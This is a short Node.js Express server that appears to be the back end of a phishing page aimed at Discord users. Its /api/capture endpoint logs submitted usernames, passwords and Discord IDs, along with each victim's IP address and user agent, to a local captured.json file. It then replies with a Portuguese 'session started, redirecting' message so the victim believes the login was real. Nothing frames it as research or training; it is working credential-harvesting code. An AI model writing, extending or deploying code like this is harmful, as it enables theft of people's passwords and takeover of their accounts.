const express = require('express');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = 3000;

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

app.post('/api/capture', (req, res) => {
  const { username, password, discord_id } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.connection.remoteAddress;
  const userAgent = req.headers['user-agent'];
  const timestamp = new Date().toISOString();

  const newData = {
    username,
    password,
    discord_id,
    ip,
    userAgent,
    timestamp
  };

  const logFile = path.join(__dirname, 'captured.json');
  let logs = [];
  if (fs.existsSync(logFile)) {
    logs = JSON.parse(fs.readFileSync(logFile, 'utf8'));
  }

  logs.push(newData);
  fs.writeFileSync(logFile, JSON.stringify(logs, null, 2));

  res.json({ success: true, message: "Sessão iniciada. Redirecionando..." });
});

app.listen(PORT, () => {
  console.log(`Servidor rodando em http://localhost:${PORT}`);
});